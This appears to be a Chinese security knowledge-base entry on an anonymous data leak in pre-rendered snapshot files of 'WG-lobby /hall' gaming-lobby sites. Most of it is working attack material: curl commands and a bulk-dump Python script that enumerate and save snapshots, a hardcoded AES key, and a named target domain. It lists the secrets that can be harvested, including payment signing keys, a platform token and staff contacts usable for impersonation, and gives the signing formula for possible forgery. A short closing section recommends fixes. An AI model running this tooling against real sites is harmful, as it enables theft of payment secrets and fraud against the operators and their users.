# WG-lobby /hall 预渲染快照：明文变体（无需 AES）

与同库 `wg-hall-version-v2-prerender-snapshot-anon-config-leak`（kb#1082）是同一条技术路线，
差别只有一个、但足以改变判定：**本部署的快照 body 是明文 JSON，不是 base64+AES 密文。**

```
{"code":1,"data":{...,"signKey":"<REDACTED>"},"siteCode":"1072","time":<epoch>}
```

所以 kb#1082 的判据「200 且 body 不以 `{` 开头 = 密文」在这里会判反；照它的脚本跑会把响应记成
`DECRYPT-FAIL` 并跳过，从而得出「拿不到东西」的假阴性。正确做法是先看首字节，再决定解不解密。

## 1. 前置条件
- 目标为 WG-lobby /hall 系大厅：`/hall/version_v2.json`、`/hall/api/**` 可达。
- 无需账号 / Cookie / Token，全程只读 GET。
- 本环境直连 443 被 RST，需经平台出口代理出网（以 env 为准）；Cloudflare 偶发 TLS EOF，重试或加 `--http1.1`。
- 明文变体不需要 cryptography / openssl；密文变体才需要。

## 2. 判据（先分类，再取数）
对任一条拼好的快照 URL，只看 body 首字节：

| 观测 | 判定 | 动作 |
|---|---|---|
| `{` 开头且 `"code":1` | **明文变体（本条）** | 直接 `json.load`，读字段 |
| 不以 `{` 开头、纯 base64、长度 %4 可解 | 密文变体 | 按 kb#1082：base64 → AES-128-ECB(`thanks,pig4cloud`) → PKCS7 unpad |
| `<!doctype` / `<html` 开头 | SPA 兜底 | 不是快照，换后缀 |
| 404 + 310B，md5 `efc88b8cf48643a977dee8ebee5aae3e` | 该 key 无快照 | 换币种/语言后缀，或换站点 |

阴性基线必须做：不存在的 key（如 `payTypeV5`）返回 404 静态壳 md5 `efc88b8cf48643a977dee8ebee5aae3e`，
跨站一致。200 与 404 的差异证明 200 是真实预渲染对象，不是 SPA 泛化兜底。

## 3. 单发复现（curl）
```bash
BASE=https://<TARGET>
UA="${ARTEX_UA:-Mozilla/5.0}"
PROXY="${HTTPS_PROXY:-}"          # 直连被 RST 时必须走平台出口代理

# 3.1 清单（明文，无需解密）
curl -sS --http1.1 -A "$UA" ${PROXY:+-x "$PROXY"} "$BASE/hall/version_v2.json" -o version_v2.json
python3 -c "import json;d=json.load(open('version_v2.json'));print(len(d),'keys');print(next(iter(d)))"

# 3.2 支付通道签名密钥（明文，175B 量级）
curl -sS --http1.1 -A "$UA" ${PROXY:+-x "$PROXY"} \
  "$BASE/hall/api/finance/payCategoryChannelList/language/en.json"
# 期望: {"code":1,"data":{...,"signKey":"<REDACTED>"},"siteCode":"<id>","time":<epoch>}

# 3.3 平台级 staticToken + geetest 标识（明文，数十 KB）
curl -sS --http1.1 -A "$UA" ${PROXY:+-x "$PROXY"} \
  "$BASE/hall/api/backstage/system/status/currency/USDT/language/en.json" -o status.json
python3 - <<'PY'
import json
d=json.load(open('status.json')); x=d.get('data',{}).get('homeGetSysInfo',{})
print('code=',d.get('code'),'token?',bool(x.get('token')),
      'geetestAppId?',bool(x.get('geetestDeviceAppId')))
PY

# 3.4 员工/客服配置（明文，3KB 量级）
curl -sS --http1.1 -A "$UA" ${PROXY:+-x "$PROXY"} \
  "$BASE/hall/api/gohal/staffAllV3/currency/USDT/language/en.json" -o staff.json

# 3.5 阴性对照（必须 404 + 310B）
curl -sS -o neg.bin -w '%{http_code} %{size_download}\n' \
  "$BASE/hall/api/finance/payTypeV5/currency/USDT/language/en.json"
md5sum neg.bin   # 期望 efc88b8cf48643a977dee8ebee5aae3e
```

## 4. 批量导出（双模脚本）
```python
#!/usr/bin/env python3
# hall_snapshot_dump.py  <base_url>
# 明文 JSON 直接落盘；密文自动 base64 + AES-128-ECB 解；两者都不像则标 RAW。
import base64, json, os, sys, time, ssl, urllib.request, urllib.error

BASE = (sys.argv[1] if len(sys.argv) > 1 else "https://<TARGET>").rstrip("/")
UA = os.environ.get("ARTEX_UA",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
    "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")
SUFFIXES = ["/currency/USDT/language/en.json", "/language/en.json",
            "/default.json", ".json"]
AESKEY = b"thanks,pig4cloud"
OUT = "snap"
os.makedirs(OUT, exist_ok=True)

ctx = ssl.create_default_context()
ctx.check_hostname = False
ctx.verify_mode = ssl.CERT_NONE

def get(url, tries=2):
    for _ in range(tries):
        try:
            req = urllib.request.Request(url, headers={"User-Agent": UA, "Accept": "*/*"})
            with urllib.request.urlopen(req, timeout=30, context=ctx) as r:
                return r.status, r.read()
        except urllib.error.HTTPError as e:
            return e.code, e.read()
        except Exception:
            time.sleep(1.5)          # TLS EOF / 连接重置
    return None, b""

def aes_dec(raw):
    try:
        from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
        from cryptography.hazmat.primitives import padding
        ct = base64.b64decode(raw, validate=False)
        if not ct or len(ct) % 16:
            return None
        d = Cipher(algorithms.AES(AESKEY), modes.ECB()).decryptor()
        pt = d.update(ct) + d.finalize()
        u = padding.PKCS7(128).unpadder()
        return u.update(pt) + u.finalize()
    except Exception:
        return None

keys = list(json.load(open("version_v2.json")).keys())
print("keys:", len(keys))
for k in keys:
    hit = None
    for s in SUFFIXES:
        st, body = get(BASE + k + s)
        if st == 200 and body:
            hit = (k + s, body)
            break
        time.sleep(0.4)
    if not hit:
        print("404  %-60s" % k)
        continue
    path, body = hit
    fn = os.path.join(OUT, path.strip("/").replace("/", "_"))
    if body[:1] == b"{":                      # ← 明文变体：直接收
        open(fn, "wb").write(body)
        try:
            j = json.loads(body)
            print("PLAIN 200 %6d %-52s code=%s" % (len(body), k, j.get("code")))
        except Exception:
            print("PLAIN 200 %6d %-52s (non-json)" % (len(body), k))
        continue
    pt = aes_dec(body)                        # ← 密文变体
    if pt:
        open(fn, "wb").write(pt)
        print("AES   200 %6d %-52s -> %dB" % (len(body), k, len(pt)))
    else:
        head = body[:40].decode("utf-8", "replace").replace("\n", " ")
        print("RAW   200 %6d %-52s %s" % (len(body), k, head))
    time.sleep(0.7)
```

## 5. 实测字段形态（uuyl10.com / siteCode 1072，值全部脱敏）
- `/hall/version_v2.json`：200 / 8137B，142 个键（键形如 `/hall/api/finance/payTypeV4`）。
- `/hall/api/finance/payCategoryChannelList/language/en.json`：200 / 175B
  → `data.signKey`、`channelAllocDimension`、`onlineOrderEffectiveTime`、`realInfoRule`、`siteCode`。
- `/hall/api/finance/payTypeV4/language/en.json`：200 / 839B
  → 同值 `data.sign_key`、`payplatformid`（本例 210083）、`payKind.charge_rate`、`min_per_money`/`max_per_money`。
  同一密钥在 payCategoryChannelList / payListV4 / payTypeV4 三处出现 ⇒ 不是单点遗留配置。
- `/hall/api/backstage/system/status/currency/USDT/language/en.json`：200 / 29130B
  → `data.homeGetSysInfo.token`（平台级 staticToken）、`geetestDeviceAppId`、`geetest_captcha_id`、
  `financeSetting`、`yuebaoGetSetting`、`userVipConfig`、`clubSetting`、`promoteGetSocialmedia`。
- `/hall/api/gohal/staffAllV3/currency/USDT/language/en.json`：200 / 2937B
  → `data.otherCustomers[]` 每项含 `customerName`（官方客服/官方代理等）/`customerNumber`、
  `userLevel`（形如 `"1,...,10004"` 的可见层级）。属员工侧配置外泄，可作社工/客服冒充面。
- 阴性：`/hall/api/finance/payTypeV5/currency/USDT/language/en.json` → 404，310B，
  md5 `efc88b8cf48643a977dee8ebee5aae3e`。

## 6. 失败时的常见原因
- **http=000 / SSL EOF / RST**：本环境直连被重置。必须走平台出口代理（或换网络），不要据此判"不存在"。
- **全部 404（310B 壳）**：后缀不对。依次试 `/currency/USDT/language/en.json`、`/language/en.json`、
  `/default.json`、`.json`；再换币种（BTC/ETH/TRY）。同类条目另有 *Trans 家族只认 `/language/{en,zh}.json`（kb#1232）。
- **body 是 base64 但解不开（padding error）**：那是密文变体但 key 不对，新版主包可能把
  `thanks,pig4cloud` 拆进字符串表（见 kb#582 / kb#165）。**不要把"解不开"当成"无数据"**。
- **body 是 HTML**：SPA 兜底或 CDN 错误页，不是快照；换后缀或核对 Host/SNI。
- **只盯 sign_key**：即使该 key 404，staticToken / staffAllV3 / withdrawSettingV3 / 游戏目录仍可能拿到，
  价值不为零；先全量枚举再判读。
- **快照带缓存**：同一 key 换查询参数或加大间隔，避免拿到旧版本（`"time"` 字段可判新鲜度）。

## 7. 影响边界（如实定级）
- 快照池是公开面的预渲染缓存，实测**不含**用户余额、账本、订单或出款队列，也不含管理员口令。
- `signKey` 是支付通道请求签名密钥，配合同库 kb#1218 的签名算法（`md5(参数串 + "&key=" + signKey)`）
  可离线复算签名；但本目标域内无活体业务后端，**未实测**能伪造下单/回调 → 只写"潜在"。
- 平台 `staticToken` 是游客态/平台级令牌候选，是否能用于写接口需活体后端独立验证，**未实测**。
- 结论：可复现的敏感配置匿名泄露，medium。不要写成"可提现/可改余额"。

## 8. 修复建议
预渲染落盘前按对象做字段脱敏（signKey/staticToken/客服账号一律剔除），
或对 `/hall/version_v2.json` 与快照目录加鉴权；前端 AES 密钥随 JS 下发，本身不是安全边界。
